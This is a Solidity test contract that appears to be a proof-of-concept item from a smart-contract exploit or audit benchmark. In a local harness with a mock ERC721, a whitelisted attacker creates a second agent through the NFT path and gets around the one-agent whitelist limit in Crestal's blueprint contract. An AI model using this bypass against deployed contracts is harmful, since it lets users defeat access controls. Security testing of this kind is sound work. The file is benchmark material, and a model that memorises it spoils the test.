// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L03_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function _setup() private {
        attacker = vm.addr(0xA11CE);
        nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        blueprint.addWhitelistAddress(address(this));

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(address(this), 3);
        nft.mint(address(this), 4);

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "proposal1", address(0), "app.crestal.network", 1
        );

        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(2)), "proposal2", address(0), "app.crestal.network", 3
        );

        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "attacker not Pickup");
        assertEq(uint256(blueprint.whitelistUsers(address(this))), 2, "this not Pickup");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bytes memory dataAttacker = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)), "proposal3", address(0), "app.crestal.network", 2
        );
        vm.prank(attacker);
        bool okAttacker = _bypass("whitelistedUserSecondAgentViaNFT", address(blueprint), dataAttacker);

        bytes memory dataThis = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(4)), "proposal4", address(0), "app.crestal.network", 4
        );
        bool okThis = _bypass("whitelistedUserSecondAgentViaNFT", address(blueprint), dataThis);

        assertTrue(okAttacker || okThis, "second agent creation via NFT path failed");

        if (okAttacker) {
            (, , bytes32[] memory ids) = blueprint.getProjectInfo(bytes32(uint256(3)));
            assertEq(ids.length, 1, "attacker second agent not created");
        } else {
            (, , bytes32[] memory ids) = blueprint.getProjectInfo(bytes32(uint256(4)));
            assertEq(ids.length, 1, "this second agent not created");
        }
    }
}
